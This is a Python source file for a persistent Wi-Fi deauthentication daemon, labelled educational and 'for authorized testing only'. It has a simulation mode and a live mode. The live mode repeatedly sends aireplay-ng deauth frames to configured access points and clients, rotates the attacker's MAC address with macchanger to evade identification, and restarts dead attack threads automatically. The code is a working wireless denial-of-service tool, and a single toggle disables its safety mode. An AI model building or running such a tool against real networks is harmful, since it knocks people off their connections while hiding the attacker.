#!/usr/bin/env python3
"""
Educational Persistent Deauth Daemon with Safety Mode
FOR AUTHORIZED TESTING ONLY
"""

import threading
import time
import json
import logging
import sys
import os
import signal
import subprocess
from pathlib import Path
import random
import re

class EducationalDeauthDaemon:
    def __init__(self, config_file="/tmp/deauth_daemon_config.json"):
        self.config_file = config_file
        self.running = False
        self.workers = {}
        self.interface = None
        self.config = {}
        self.safety_mode = True  # Default to SAFE mode
        
        # Setup logging
        self.setup_logging()
        
        # Signal handlers for graceful shutdown
        signal.signal(signal.SIGINT, self.signal_handler)
        signal.signal(signal.SIGTERM, self.signal_handler)
    
    def setup_logging(self):
        """Setup logging for the daemon"""
        log_dir = "/tmp/deauth_daemon_logs"
        os.makedirs(log_dir, exist_ok=True)
        
        logging.basicConfig(
            level=logging.INFO,
            format='%(asctime)s - %(levelname)s - %(message)s',
            handlers=[
                logging.FileHandler(f"{log_dir}/deauth_daemon.log"),
                logging.StreamHandler(sys.stdout)
            ]
        )
        self.logger = logging.getLogger(__name__)
    
    def signal_handler(self, signum, frame):
        """Handle shutdown signals"""
        self.logger.info(f"Received signal {signum}, shutting down...")
        self.stop()
    
    def load_config(self):
        """Load configuration from file"""
        try:
            if Path(self.config_file).exists():
                with open(self.config_file, 'r') as f:
                    self.config = json.load(f)
                
                # Load safety mode setting
                self.safety_mode = self.config.get('global_settings', {}).get('safety_mode', True)
                
                self.logger.info("Configuration loaded successfully")
                self.logger.info(f"SAFETY MODE: {'ENABLED' if self.safety_mode else 'DISABLED'}")
                return True
            else:
                self.logger.error("Configuration file not found")
                return False
        except Exception as e:
            self.logger.error(f"Error loading config: {e}")
            return False
    
    def save_config(self):
        """Save current configuration to file"""
        try:
            # Ensure safety mode is saved in config
            if 'global_settings' not in self.config:
                self.config['global_settings'] = {}
            self.config['global_settings']['safety_mode'] = self.safety_mode
            
            with open(self.config_file, 'w') as f:
                json.dump(self.config, f, indent=2)
            self.logger.info("Configuration saved")
            return True
        except Exception as e:
            self.logger.error(f"Error saving config: {e}")
            return False
    
    def create_default_config(self):
        """Create a default configuration file"""
        default_config = {
            "interface": "wlan0",
            "targets": [
                {
                    "bssid": "AA:BB:CC:DD:EE:FF",
                    "clients": ["11:22:33:44:55:66", "22:33:44:55:66:77"],
                    "enabled": True,
                    "mac_rotation_interval": 60,
                    "deauth_interval": 5
                }
            ],
            "global_settings": {
                "max_workers": 5,
                "health_check_interval": 30,
                "log_retention_days": 7,
                "safety_mode": True  # Default to safe mode
            }
        }
        
        self.config = default_config
        self.safety_mode = True
        self.save_config()
        self.logger.info("Default configuration created")
    
    def toggle_safety_mode(self, enable=None):
        """Toggle safety mode on/off"""
        if enable is None:
            self.safety_mode = not self.safety_mode
        else:
            self.safety_mode = enable
        
        # Update config
        if 'global_settings' not in self.config:
            self.config['global_settings'] = {}
        self.config['global_settings']['safety_mode'] = self.safety_mode
        self.save_config()
        
        status = "ENABLED" if self.safety_mode else "DISABLED"
        self.logger.warning(f"SAFETY MODE {status}")
        
        if not self.safety_mode:
            self.logger.warning("WARNING: Safety mode is DISABLED - Actual packets may be sent!")
            self.logger.warning("Only use on networks you own with explicit permission!")
        
        return self.safety_mode
    
    def validate_mac(self, mac):
        """Validate MAC address format"""
        return re.match(r'^([0-9A-Fa-f]{2}[:-]){5}([0-9A-Fa-f]{2})$', mac)
    
    def run_command(self, cmd):
        """Execute system command"""
        try:
            result = subprocess.run(cmd, shell=True, capture_output=True, text=True)
            return result.stdout, result.stderr
        except Exception as e:
            return None, str(e)
    
    def change_mac_address(self, interface):
        """Change MAC address - respects safety mode"""
        if self.safety_mode:
            # Simulation mode
            new_mac = f"02:{random.randint(0,255):02x}:{random.randint(0,255):02x}:{random.randint(0,255):02x}:{random.randint(0,255):02x}:{random.randint(0,255):02x}"
            self.logger.info(f"SAFE MODE: Simulated MAC change to: {new_mac}")
            return True
        else:
            # Actual MAC change
            try:
                self.run_command(f"sudo ip link set {interface} down")
                stdout, stderr = self.run_command(f"sudo macchanger -r {interface}")
                self.run_command(f"sudo ip link set {interface} up")
                
                # Get new MAC
                stdout, stderr = self.run_command(f"macchanger -s {interface}")
                if stdout:
                    match = re.search(r'Current MAC:\s*([0-9a-f:]+)', stdout)
                    if match:
                        new_mac = match.group(1)
                        self.logger.info(f"MAC changed to: {new_mac}")
                        return True
                return False
            except Exception as e:
                self.logger.error(f"Error changing MAC: {e}")
                return False
    
    def send_deauth_packet(self, bssid, client_mac, reason_code):
        """Actually send deauth packet - only when safety mode is off"""
        try:
            cmd = f"sudo aireplay-ng --deauth 1 -a {bssid} -c {client_mac} -h {self.current_mac} --reason {reason_code} {self.config['interface']}"
            stdout, stderr = self.run_command(cmd)
            
            if "sent DeAuth" in str(stdout):
                return True
            else:
                self.logger.error(f"Deauth failed: {stderr}")
                return False
        except Exception as e:
            self.logger.error(f"Error sending deauth: {e}")
            return False
    
    def send_deauth_simulation(self, bssid, client_mac, reason_code):
        """Simulate sending deauth packet"""
        reason_codes = {
            1: "Unspecified",
            2: "Invalid authentication", 
            3: "Leaving network",
            4: "Inactivity",
            5: "Too many stations",
            6: "Non-authenticated class 2 frame",
            7: "Non-associated class 3 frame",
            8: "Disassociated - leaving BSS",
            9: "Reassociation required"
        }
        
        self.logger.info(f"SAFE MODE: Simulated deauth to {client_mac} from {bssid} - Reason {reason_code} ({reason_codes.get(reason_code, 'Unknown')})")
        return True
    
    def worker_thread(self, target_config, worker_id):
        """Worker thread for continuous deauth operations"""
        self.logger.info(f"Worker {worker_id} started for BSSID: {target_config['bssid']}")
        self.logger.info(f"Safety mode: {'ENABLED (SIMULATION)' if self.safety_mode else 'DISABLED (LIVE)'}")
        
        mac_rotation_counter = 0
        reason_cycle = [1, 2, 3, 4, 5, 6, 7, 8, 9]
        current_reason_index = 0
        
        # Initialize current MAC
        self.current_mac = "00:00:00:00:00:00"
        self.change_mac_address(self.config['interface'])
        
        while self.running and target_config['enabled']:
            try:
                # MAC address rotation
                if mac_rotation_counter >= target_config['mac_rotation_interval']:
                    self.change_mac_address(self.config['interface'])
                    mac_rotation_counter = 0
                
                # Send deauth to each client
                for client_mac in target_config['clients']:
                    if self.validate_mac(client_mac):
                        reason_code = reason_cycle[current_reason_index]
                        
                        if self.safety_mode:
                            # Simulation mode
                            self.send_deauth_simulation(target_config['bssid'], client_mac, reason_code)
                        else:
                            # Live mode - actual packets
                            if self.send_deauth_packet(target_config['bssid'], client_mac, reason_code):
                                self.logger.info(f"LIVE: Deauth sent to {client_mac} (Reason: {reason_code})")
                            else:
                                self.logger.error(f"LIVE: Failed to send deauth to {client_mac}")
                        
                        # Cycle to next reason code
                        current_reason_index = (current_reason_index + 1) % len(reason_cycle)
                    else:
                        self.logger.warning(f"Invalid MAC address in worker {worker_id}: {client_mac}")
                
                # Increment counters and wait
                mac_rotation_counter += target_config['deauth_interval']
                time.sleep(target_config['deauth_interval'])
                
            except Exception as e:
                self.logger.error(f"Error in worker {worker_id}: {e}")
                time.sleep(10)  # Wait before retrying
        
        self.logger.info(f"Worker {worker_id} stopped")
    
    def health_monitor(self):
        """Monitor health of worker threads"""
        self.logger.info("Health monitor started")
        
        while self.running:
            try:
                # Check if any workers have died and restart them
                dead_workers = []
                for worker_id, (worker_thread, target_config) in self.workers.items():
                    if not worker_thread.is_alive():
                        self.logger.warning(f"Worker {worker_id} died, restarting...")
                        dead_workers.append(worker_id)
                
                # Restart dead workers
                for worker_id in dead_workers:
                    target_config = self.workers[worker_id][1]
                    self.start_worker(target_config, worker_id)
                
                # Log status
                active_workers = len([w for w in self.workers.values() if w[0].is_alive()])
                self.logger.info(f"Health check: {active_workers} active workers, Safety: {'ON' if self.safety_mode else 'OFF'}")
                
                time.sleep(self.config['global_settings']['health_check_interval'])
                
            except Exception as e:
                self.logger.error(f"Health monitor error: {e}")
                time.sleep(30)
    
    def start_worker(self, target_config, worker_id=None):
        """Start a worker thread for a target"""
        if worker_id is None:
            worker_id = f"worker_{len(self.workers) + 1}"
        
        worker_thread = threading.Thread(
            target=self.worker_thread,
            args=(target_config, worker_id),
            daemon=True
        )
        
        self.workers[worker_id] = (worker_thread, target_config)
        worker_thread.start()
        self.logger.info(f"Started worker {worker_id}")
        
        return worker_id
    
    def stop_worker(self, worker_id):
        """Stop a specific worker"""
        if worker_id in self.workers:
            self.logger.info(f"Stopping worker {worker_id}")
            del self.workers[worker_id]
            return True
        return False
    
    def start(self):
        """Start the daemon"""
        if self.running:
            self.logger.warning("Daemon already running")
            return False
        
        self.logger.info("Starting educational deauth daemon...")
        
        # Load configuration
        if not self.load_config():
            self.logger.info("Creating default configuration")
            self.create_default_config()
        
        self.running = True
        
        # Display safety mode warning
        if not self.safety_mode:
            self.logger.warning("=" * 60)
            self.logger.warning("WARNING: SAFETY MODE IS DISABLED")
            self.logger.warning("ACTUAL DEAUTH PACKETS WILL BE SENT!")
            self.logger.warning("Ensure you have explicit permission!")
            self.logger.warning("=" * 60)
        else:
            self.logger.info("Safety mode ENABLED - Running in simulation only")
        
        # Start workers for each enabled target
        for target in self.config['targets']:
            if target['enabled']:
                self.start_worker(target)
        
        # Start health monitor
        health_thread = threading.Thread(target=self.health_monitor, daemon=True)
        health_thread.start()
        
        self.logger.info("Daemon started successfully")
        return True
    
    def stop(self):
        """Stop the daemon"""
        self.logger.info("Stopping daemon...")
        self.running = False
        
        # Wait for workers to finish
        max_wait_time = 10
        start_time = time.time()
        
        for worker_id, (worker_thread, _) in self.workers.items():
            if worker_thread.is_alive():
                worker_thread.join(timeout=max_wait_time)
        
        self.workers.clear()
        self.logger.info("Daemon stopped")
    
    def status(self):
        """Get daemon status"""
        status_info = {
            "running": self.running,
            "safety_mode": self.safety_mode,
            "active_workers": len([w for w in self.workers.values() if w[0].is_alive()]),
            "total_workers": len(self.workers),
            "targets": len(self.config.get('targets', [])),
            "enabled_targets": len([t for t in self.config.get('targets', []) if t.get('enabled', False)])
        }
        return status_info

def interactive_setup():
    """Interactive setup for the daemon"""
    print("=== Educational Deauth Daemon Setup ===")
    print("FOR AUTHORIZED TESTING ONLY\n")
    
    daemon = EducationalDeauthDaemon()
    
    # Check if config exists
    if Path(daemon.config_file).exists():
        choice = input("Configuration exists. (R)eload, (O)verwrite, or (Q)uit? ").lower()
        if choice == 'q':
            return
        elif choice == 'o':
            daemon.create_default_config()
    else:
        daemon.create_default_config()
    
    # Safety mode configuration
    safety_choice = input("\nEnable safety mode? (Y/n): ").lower().strip()
    if safety_choice == 'n':
        confirm = input("WARNING: Disabling safety mode will send ACTUAL packets. Continue? (y/N): ").lower()
        if confirm == 'y':
            daemon.toggle_safety_mode(False)
            print("Safety mode DISABLED - Actual packets will be sent!")
        else:
            daemon.toggle_safety_mode(True)
            print("Safety mode ENABLED - Simulation only")
    else:
        daemon.toggle_safety_mode(True)
        print("Safety mode ENABLED - Simulation only")
    
    # Start daemon
    if daemon.start():
        print("Daemon started successfully")
        print(f"Safety mode: {'ENABLED (Simulation)' if daemon.safety_mode else 'DISABLED (Live)'}")
        print("Running in background...")
        print("Check logs in /tmp/deauth_daemon_logs/")
        print("Press Ctrl+C to stop")
        
        # Keep main thread alive
        try:
            while daemon.running:
                time.sleep(1)
        except KeyboardInterrupt:
            daemon.stop()
    else:
        print("Failed to start daemon")

def daemon_control():
    """Control interface for the daemon"""
    print("=== Educational Deauth Daemon Control ===")
    print("1. Start daemon")
    print("2. Stop daemon") 
    print("3. Status")
    print("4. Toggle safety mode")
    print("5. Edit configuration")
    print("6. View logs")
    print("7. Exit")
    
    daemon = EducationalDeauthDaemon()
    daemon.load_config()  # Load config but don't start
    
    while True:
        try:
            choice = input("\nSelect option: ").strip()
            
            if choice == '1':
                if daemon.start():
                    print("Daemon started")
                else:
                    print("Failed to start daemon")
                    
            elif choice == '2':
                daemon.stop()
                print("Daemon stopped")
                
            elif choice == '3':
                status = daemon.status()
                print(f"Running: {status['running']}")
                print(f"Safety mode: {'ENABLED' if status['safety_mode'] else 'DISABLED'}")
                print(f"Active workers: {status['active_workers']}")
                print(f"Enabled targets: {status['enabled_targets']}")
                
            elif choice == '4':
                current = daemon.safety_mode
                if current:
                    confirm = input("Disable safety mode? Actual packets will be sent! (y/N): ").lower()
                    if confirm == 'y':
                        daemon.toggle_safety_mode(False)
                        print("Safety mode DISABLED")
                    else:
                        print("Safety mode remains ENABLED")
                else:
                    daemon.toggle_safety_mode(True)
                    print("Safety mode ENABLED")
                    
            elif choice == '5':
                subprocess.run(['nano', daemon.config_file])
                daemon.load_config()
                print("Configuration reloaded")
                
            elif choice == '6':
                log_file = "/tmp/deauth_daemon_logs/deauth_daemon.log"
                if Path(log_file).exists():
                    subprocess.run(['tail', '-20', log_file])
                else:
                    print("No log file found")
                    
            elif choice == '7':
                daemon.stop()
                break
                
        except KeyboardInterrupt:
            print("\nExiting...")
            daemon.stop()
            break

if __name__ == "__main__":
    if len(sys.argv) > 1:
        if sys.argv[1] == "start":
            daemon = EducationalDeauthDaemon()
            daemon.start()
            try:
                while daemon.running:
                    time.sleep(1)
            except KeyboardInterrupt:
                daemon.stop()
        elif sys.argv[1] == "stop":
            daemon = EducationalDeauthDaemon()
            daemon.stop()
        elif sys.argv[1] == "status":
            daemon = EducationalDeauthDaemon()
            daemon.load_config()
            status = daemon.status()
            print(json.dumps(status, indent=2))
        elif sys.argv[1] == "safety-on":
            daemon = EducationalDeauthDaemon()
            daemon.load_config()
            daemon.toggle_safety_mode(True)
            print("Safety mode ENABLED")
        elif sys.argv[1] == "safety-off":
            daemon = EducationalDeauthDaemon()
            daemon.load_config()
            confirm = input("WARNING: This will send ACTUAL deauth packets. Continue? (y/N): ").lower()
            if confirm == 'y':
                daemon.toggle_safety_mode(False)
                print("Safety mode DISABLED")
            else:
                print("Safety mode unchanged")
        elif sys.argv[1] == "control":
            daemon_control()
        else:
            print("Usage: python3 deauth_daemon.py [start|stop|status|safety-on|safety-off|control]")
    else:
        interactive_setup()